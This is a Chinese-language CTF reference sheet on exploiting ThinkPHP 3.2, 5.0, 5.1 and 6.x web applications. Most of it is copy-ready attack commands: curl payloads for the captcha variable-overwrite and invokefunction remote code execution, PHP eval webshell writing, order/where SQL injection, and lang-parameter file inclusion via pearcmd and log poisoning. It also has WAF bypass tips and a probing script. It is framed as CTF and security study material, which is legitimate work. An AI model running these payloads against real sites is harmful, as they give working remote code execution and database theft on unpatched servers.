---
title: CTF Web - ThinkPHP 5.0/5.1/6.x RCE 与 SQL 注入
categories: ["web"]
topics:
  - ThinkPHP 指纹与定版
  - 5.0.x 变量覆盖 RCE
  - 兼容模式任意方法调用
  - ThinkPHP SQL 注入
  - 6.x 多语言文件包含
  - runtime 日志与调试泄露
signals:
  - "X-Powered-By: ThinkPHP"
  - "?s=/index/index"
  - /index.php?s=captcha
  - invokefunction
  - think_lang
  - runtime/log
load_when: 目标出现 `?s=` 兼容模式路由、`X-Powered-By` 含 ThinkPHP 或 ThinkPHP 风格错误页，需要定版本并选 RCE、SQL 注入或文件包含路线时。
---

# CTF Web - ThinkPHP 5.0/5.1/6.x RCE 与 SQL 注入

> **适用版本**: ThinkPHP 3.2.x、5.0.0–5.0.24、5.1.0–5.1.41、6.0.0–6.1.x（含 6.0.1–6.0.13 多语言文件包含）
> **最后更新**: 2026-12-06
> **覆盖**: 指纹与定版、5.0.x 变量覆盖、5.x 兼容模式任意方法调用、5.1.x SQL 注入、6.x lang 文件包含、日志与调试泄露
> **边界**: 反序列化链细节见 `knowledge/web-deserialization.md`；pearcmd/临时文件包含通用手法见 `knowledge/web-php-frameworks.md`
> **参考**: vulhub thinkphp 环境、chybeta 5.0.0–5.0.23 分析、ctfshow 专题题解等 8 条，见文末

---

## 识别与 Triage

ThinkPHP 的利用面几乎由**大版本 + 是否开强制路由 + 是否装 think-captcha + 是否开多语言**四项决定，先把这四项探明再打。

1. 头与错误页：`X-Powered-By: ThinkPHP`（3.2 会带版本号，5/6 多数不带，**无此头不能否证**）；异常页 footer 常有 `ThinkPHP V5.1.41 { Fast & Simple OOP PHP Framework }` 字样。
2. 路由形态：`/index.php/index/index` 能通 → pathinfo 模式；`/index.php?s=/index/index` 能通 → 兼容模式开启（`var_pathinfo` 默认 `s`）。
3. 目录痕迹：`/runtime/log/YYYYMM/DD.log`、`/runtime/cache/`、`/runtime/session/`、`/public/index.php`（5.1+ 默认 webroot 是 `public`，webroot 配错时可直接访问）。
4. 模板常量残留：HTML 里出现未替换的 `__PUBLIC__`、`__STATIC__`、`__ROOT__` → 模板编译/静态资源路径配置异常，常伴随目录穿越。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| `?s=/` 有回显、`/index/index` 404 | 兼容模式开着、pathinfo 没开 | 所有 payload 走 `?s=` |
| `?s=captcha` 返回图片或 404 但 200 | 装了 think-captcha | 试 `_method=__construct` 覆盖 |
| `?s=index/\think\app/invokefunction` 报"控制器不存在" | 已开强制路由或版本已修 | 换 `\think\Request/input` 或转 SQL 注入 |
| 首页语言被 `?lang=` 改变 | 多语言开启 | 直接打 `lang=../../` 包含 |

---

## 核心知识点

### 版本—漏洞对照

| 版本区间 | 漏洞 | 前置条件 |
|----------|------|----------|
| 5.0.0–5.0.23 | `_method=__construct` 变量覆盖 → `filter` 注入 RCE | 装了 think-captcha（有 `?s=captcha` 路由），5.0.24 修复 |
| 5.0.5–5.0.22 | 兼容模式任意类任意方法调用 | 未开强制路由（`url_route_must=false`） |
| 5.1.0–5.1.30 | 同上 | 未开强制路由，2018-12-10 修复 |
| 5.1.16–5.1.22 | `order` 参数 SQL 注入 | 业务把用户数组直传 `order()` |
| 5.1.x 全程 | `where` map 表达式注入 | 业务把用户数组直传 `where()` |
| 6.0.1–6.0.13 / 5.0.x / 5.1.x | 多语言 `lang` 参数文件包含 | 开启多语言（QVD-2022-46174，未分配 CVE） |
| 3.2.x | `where('id='.$id)` 拼接、`_string`/`comment` 注入 | 业务拼接 SQL |

### 5.0.x 变量覆盖 RCE（captcha 链）

`thinkphp/library/think/Request.php` 的 `method()`（5.0.23 约 512 行）信任 `$_POST`：

```php
if (isset($_POST[Config::get('var_method')])) {          // var_method 默认 '_method'
    $this->method = strtoupper($_POST[Config::get('var_method')]);
    $this->{$this->method}($_POST);                       // 任意方法调用
}
```

`Request::__construct($options = [])` 用 `property_exists($this, $name)` 循环把数组键写成属性，因此 `_method=__construct&filter[]=system` 能把 `filter` 属性改成 `system`；随后 `param()` → `input()` → `getFilter()` → `array_walk_recursive($data, [$this,'filterValue'], $filter)` 对每个参数值调用 `call_user_func`。

为什么入口是 `?s=captcha`：`think-captcha` 在 `vendor/topthink/think-captcha/src/helper.php` 用 `Route::get('captcha', ...)` 注册了 method 型路由，`App::exec()` 的 `case 'method'` 分支会走 `Request::instance()->param()`，这是唯一无需业务代码就触发 `input()` 的入口。

### 5.x 兼容模式任意方法调用

未开强制路由时，`?s=` 的值按 `模块/控制器/方法` 解析，且控制器段可以写成 `\命名空间\类`，于是能调用框架内部任意类的任意 public 方法：

- `\think\app/invokefunction` → `call_user_func_array`，直达任意函数
- `\think\Request/input` → `filter[]=system`，等价于给所有输入套 system 过滤器
- `\think\template\driver\file/write` → 写任意文件（`cacheFile` + `content`）
- `\think\view\driver\Think/__call` → 记录的方法名不被校验，`display` 直接 `eval` 模板内容

### 5.1.x SQL 注入

两个真实入口，都是**框架把用户可控数组当表达式用**：

1. `order()`：`Builder::parseOrder()` / `parseKey()` 不回表校验，键名原样拼进 `ORDER BY`。业务若 `order($request->param('orderby'))`，`orderby[id`|updatexml(...)]` 里的 `id` 可注入。
2. `where()` 的 map 形式：`parseWhereItem()` 里 `elseif ('exp' == $exp) { $whereStr .= $key . ' ' . $val[1]; }` 直接拼值，绕过 `parseValue()` 的引号转义。业务若 `where($request->param('id'))`，`id[0]=exp&id[1]=...` 即可。

3.2 的老写法（`where('id='.$id)`）走 `$map['_string']` → `parseThinkWhere()` 输出 `( id=1' )`，用 `)` + `union` 闭合；`comment()` 用 `/**/` 包裹，用 `*/` 闭合。

### 6.x 多语言文件包含

`LoadLangPack::handle()` → `detect($request)` 依次取 `GET['lang']`、`think-lang` 头、`think_lang` Cookie，无过滤；`allow_lang_list` 为空时任意值都能成为语言集，随后 `Lang::load()` 拼 `vendor/topthink/framework/src/lang/` + 值做 `include`。所以 `lang=../../../../public/index` 只是路径问题，`lang=.../pearcmd` + argv 就能写马（需 `register_argc_argv=On` 且装了 pear）。

### 日志与调试

- `app_debug=true` 时异常页带完整调用栈、SQL、变量内容；SQL 报错页会回显整条 SQL，注入时用来确认列数。
- TP5 日志：`/runtime/log/YYYYMM/DD.log`（如 `/runtime/log/202105/17.log`），把 `<?php ...?>` 塞进 UA/参数再请求一次即可落地。
- TP3.2 日志：`/Application/Runtime/Logs/`、`/Runtime/Logs/`、`/Application/Runtime/Logs/Home/`。
- `runtime/session`、`runtime/cache` 常可直读，做 `session.upload_progress` 或写马时是天然的落地点。

### 中间件与变量路由

TP6 的 `Route::rule('hello/:name', 'index/hello')` 会把 URL 段写进 `$request->param()`；若业务随后 `$request->param()` 整体进 `where()`/`order()`/`filter`，等于把路由变量变成注入点。中间件白名单（`app/middleware.php`）漏配控制器时，`?s=admin/flag/index` 这类越权比 RCE 更快。

---

## 攻击链与解题流程

### Step 1: 指纹与定版

**目的**: 把版本钉在 5.0.x / 5.1.x / 6.x，并确认 `?s=` 兼容模式是否可用。

**命令**:

```bash
curl -si 'http://T/' | grep -iE 'x-powered-by|thinkphp'
curl -s  'http://T/index.php?s=/index/index' -o /dev/null -w '%{http_code}\n'
curl -s  'http://T/index.php/index/index'    -o /dev/null -w '%{http_code}\n'
curl -s  'http://T/index.php?s=/index/\think\app/invokefunction' | head -c 200
```

**失败分支**:
- `?s=` 404、`/index/index` 200 → 兼容模式关闭，跳到 Step 5 打 SQL 注入。
- `invokefunction` 报"控制器不存在" → 强制路由已开，试 `\think\Request/input`，仍不行转 SQL 注入。
- 两个形态都 404 → 入口不在根目录，试 `/public/index.php`、`/admin.php`。

### Step 2: 5.0.x 变量覆盖探测

**目的**: 判断是否命中 ≤5.0.23 的 `__construct` 覆盖链。

**命令**:

```bash
curl -s -X POST 'http://T/index.php?s=captcha' \
  --data-urlencode '_method=__construct' \
  --data-urlencode 'filter[]=system' \
  --data-urlencode 'method=get' \
  --data-urlencode 'get[]=id'
```

**失败分支**:
- 返回验证码图片 → `?s=captcha` 路由存在但 `_method` 未生效，检查版本是否 ≥5.0.24。
- 500 且栈里有 `method()` → 版本对但参数名错，换 `var_method`（自定义过时）。
- 无回显 → 换 `server[REQUEST_METHOD]=id` 走 `server()` 分支。

### Step 3: 5.x 兼容模式任意方法调用

**目的**: 用框架内部类直接执行命令或写马，绕过业务路由。

**命令**:

```bash
# 5.0.15+ 任意函数
curl -s 'http://T/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=id'

# 5.1.0–5.1.30 走 Request::input 的过滤器
curl -s 'http://T/index.php?s=index/\think\Request/input&filter[]=system&data=id'

# 5.1.x 写马
curl -s 'http://T/index.php?s=index/\think\template\driver\file/write&cacheFile=shell.php&content=<?php eval($_POST[1]);?>'
```

**失败分支**:
- 只回显 `id` 原文 → `filter` 没生效，`data` 换成 `vars[1][]` 或改用 `invokefunction`。
- 写马 404 → `cacheFile` 是相对 `runtime/temp/` 的，去 `/runtime/temp/shell.php` 找。
- WAF 拦 `invokefunction`/`write` → 用大小写 `/Write`、`%5C` 编码、`?s=/index/\think\view\driver\Think/__call&method=display&params[]=...`。

### Step 4: SQL 注入拿库

**目的**: 业务把参数直传 `order()`/`where()` 时，用报错注入拿表名。

**命令**:

```bash
# 5.1.16–5.1.22 order 注入
curl -s "http://T/index/index/index?orderby[id\`|updatexml(1,concat(0x7,user(),0x7e),1)%23]=1"

# where map 表达式注入
curl -s "http://T/index/index/index?id[0]=exp&id[1]==0%20union%20select%201,group_concat(table_name),3,4%20from%20information_schema.tables%20where%20table_schema=database()%23"
```

**失败分支**:
- 页面无报错 → `app_debug` 关了，改盲注或先打日志包含。
- 参数被 `htmlspecialchars` 过滤 → 检查 `DEFAULT_FILTER`，方括号数组可能被 `filter` 打散，改用 `id[0]`/`id[1]` 分号。
- 注入点在 `_string` → payload 要闭合 `)`，形如 `?id=0)union select 1,2,3%23`。

### Step 5: 6.x 多语言包含

**目的**: `lang` 可控时把 `include` 变成任意文件包含，进而 RCE。

**命令**:

```bash
# 探测：包含一个必然报错的路径，500 说明拼接点在
curl -s -o /dev/null -w '%{http_code}\n' 'http://T/?lang=../../../../../public/index'

# pearcmd 写马（需 register_argc_argv=On 且装了 pear）
curl -sg 'http://T/?+config-create+/&lang=../../../../../../../../../../../usr/local/lib/php/pearcmd&/+shell.php'

# 也可以包含日志：先请求一次带马 UA，再包含日志
curl -s -A '<?php system($_GET[1]);?>' 'http://T/?lang=../../../../runtime/log/202612/06'
```

**失败分支**:
- `?lang=` 无任何变化 → 多语言没开，检查 `LoadLangPack` 中间件或 `lang_switch_on`。
- 包含成功但空白 → 目标文件是 PHP 会被执行，用 `php://filter` 前缀读源码。
- pearcmd 不存在 → 换日志包含、session 包含或 `data://`。

### Step 6: 落地 flag

**目的**: 从 `runtime` 日志、异常页、`/public/` 目录找到 flag 或执行回显。

**命令**:

```bash
curl -s 'http://T/runtime/log/202612/06.log' | tail -50
curl -s 'http://T/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=cat%20/f*'
```

**失败分支**:
- 日志 404 → 查 `/runtime/log/` 是否存在、日期格式是否 `YYYYMM/DD.log`。
- 命令执行无回显 → 试 `assert`、`file_put_contents` 写马、或 `system` 被禁改 `passthru`。

---

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
|------|----------|------|
| captcha 覆盖 | 5.0.x ≤5.0.23 且装 think-captcha | `_method=__construct&filter[]=system&method=get&get[]=id`，`method=get` 仅为过后续校验 |
| invokefunction | 5.0.5–5.0.22 / 5.1.0–5.1.30 | `?s=index/\think\app/invokefunction&function=call_user_func_array` |
| Request::input | 同上，WAF 禁 invokefunction | `filter[]=system&data=id`，过滤器即 `call_user_func` |
| 写马 | 5.1.x，有写权限 | `cacheFile` 相对 `runtime/temp/`，`content` 需 URL 编码 |
| `Think/__call` | 5.1.x，WAF 禁 display/write | `method=display&params[]=<?php ...?>` 直接 eval |
| 大小写绕过 | Linux 文件名/方法不敏感 | `/Write`、`/WRITE`、`invokeFunction`，逐个试 |
| order 注入 | 5.1.16–5.1.22，业务传数组 | 键名拼进 `ORDER BY`，用 `updatexml` 报错 |
| where exp 注入 | 任意版本，业务传数组 | `id[0]=exp&id[1]=...` 绕过 `parseValue` |
| `_string` 注入 | 3.2，业务拼接 SQL | 闭合 `)`，`?id=0)union select 1,2,3%23` |
| lang 文件包含 | 6.0.1–6.0.13 / 5.x，多语言开 | `lang=../../`，可拼 pearcmd 或日志 |
| 日志包含 | 有写点 + 能包含 | 马写 UA，路径 `/runtime/log/YYYYMM/DD.log` |
| 反序列化 | 有 `unserialize` 落点 | 5.1.38 用 `think\process\pipes\Windows` 入口 |

---

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
|------|------|------|
| Python | 3.10+ | 跑探测脚本 |
| requests | 2.31+ | HTTP 与会话保持 |
| curl | 8.x | 手工单发验证 |
| nuclei | 3.x | 批量指纹（`thinkphp-detect` 模板） |

### 探测脚本

```python
#!/usr/bin/env python3
# tp_probe.py —— ThinkPHP 指纹 + 版本区间 + 可利用点探测
import re, sys, requests

BASE = sys.argv[1].rstrip('/')
S = requests.Session()
S.headers['User-Agent'] = 'Mozilla/5.0'

def probe(path, **kw):
    url = f'{BASE}{path}'
    try:
        r = S.get(url, timeout=8, allow_redirects=False, **kw)
        return r.status_code, r.text[:400]
    except Exception as e:
        return -1, str(e)

def main():
    info = {}
    code, body = probe('/')
    hdr = S.get(BASE + '/', timeout=8).headers.get('X-Powered-By', '')
    info['x-powered-by'] = hdr
    m = re.search(r'ThinkPHP V?([\d.]+)', body)
    info['footer_version'] = m.group(1) if m else None
    info['s_compat'] = probe('/index.php?s=/index/index')[0] == 200
    info['pathinfo'] = probe('/index.php/index/index')[0] == 200
    info['captcha'] = probe('/index.php?s=captcha')[0] == 200
    code, body = probe('/index.php?s=index/\\think\\app/invokefunction&function=phpinfo&vars[0]=1')
    info['invokefunction'] = 'PHP Version' in body or code == 200
    info['runtime_log'] = probe('/runtime/log/')[0]
    for k, v in info.items():
        print(f'{k:16} {v}')

if __name__ == '__main__':
    main()
```

---



## 易错点与验证

| 易错点 | 症状 | 验证方法 |
|--------|------|----------|
| 把 `X-Powered-By` 当定版依据 | 头里没有版本号就卡住 | 看异常页 footer、`/index.php?s=` 行为、`.git`/`composer.json` |
| 兼容模式 payload 少了前导 `\` | 报"控制器不存在" | 必须是 `index/\think\app/invokefunction`，首段 `index` 是模块名 |
| 以为 `?s=captcha` 一定通 | 404 或图片回显 | 先 `curl -s 'http://T/index.php?s=captcha'` 看是否返回 PNG |
| `filter[]=system` 覆盖后 `get[]` 不生效 | 200 但无命令输出 | 换 `server[REQUEST_METHOD]=id`；确认 `method=get` 未把 `get` 覆盖成空 |
| 写马路径猜错 | `/shell.php` 404 | TP5 的 `cacheFile` 相对 `runtime/temp/`，且模板编译需 `tpl_cache` |
| `%23` 没编码 | 注入截断在 `#` 处 | 管道里用 `--data-urlencode` 或 `%23` |
| `lang` 包含 500 就放弃 | 以为是 WAF | 500 往往是路径正确但文件不存在，换 `public/index`、日志文件 |
| 拿 5.1.38 反序列化链打 5.0 | 反序列化失败 | 链只对 5.1.38 附近版本成立，先定版 |
| 日志日期算错 | 404 | 路径是 `YYYYMM/DD.log`，按服务器时区 |

---

## 进阶方向

1. **phpggc 链**：`phpggc -p phar ThinkPHP/RCE1` 做 phar 反序列化；`Windows`+`Pivot` 链适配 5.1.38。
2. **模板引擎 RCE**：`TMPL_ENGINE_TYPE=php` 时 `show()/fetch()` 走 `eval('?>'.$content)`；`assign` 的 `extract` 可覆盖 `$_content`。
3. **filter 链升华**：`Request` 的 `filter` 可设成数组 `[system, base64_decode]` 形成调用链，绕过单函数禁用。
4. **路由变量注入**：`Route::rule('user/:id', ...)` + `$request->param()` 整体进 `where()`，等价于把注入点移到 path。
5. **Swagger/ThinkAdmin 后台**：ThinkAdmin、FastAdmin 类二次开发站有大量已知后台 RCE，指纹搜 `ThinkAdmin`，后台入口多为 `/admin.php`。

---

## 参考来源

- vulhub ThinkPHP 5.0.23 RCE 环境与说明: https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md （访问于 2026-12-06）
- vulhub ThinkPHP 6.x 多语言文件包含: https://github.com/vulhub/vulhub/blob/master/thinkphp/lang-rce/README.zh-cn.md （访问于 2026-12-06）
- chybeta《ThinkPHP 5.0.0~5.0.23 变量覆盖分析》: https://chybeta.github.io/2018/12/16/ThinkPHP-5-0-0-5-0-23-RCE%E5%88%86%E6%9E%90/ （访问于 2026-12-06）
- inhann《ThinkPHP 多语言本地文件包含》: https://inhann.top/2022/12/12/thinkphp_lang/ （访问于 2026-12-06）
- c1oudfl0w0《ctfshow ThinkPHP 专题》: https://c1oudfl0w0.github.io/blog/2023/11/18/ctfshow-ThinkPHP%E4%B8%93%E9%A2%98/ （访问于 2026-12-06）
- ThinkPHP 官方仓库（5.1 → 6.x 变更与安全修复）: https://github.com/top-think/framework （访问于 2026-12-06）
- ThinkPHP 5.1 官方文档·路由与 URL: https://www.kancloud.cn/manual/thinkphp5_1/353955 （访问于 2026-12-06）
- projectdiscovery nuclei `thinkphp-detect` 模板: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/technologies/thinkphp-detect.yaml （访问于 2026-12-06）
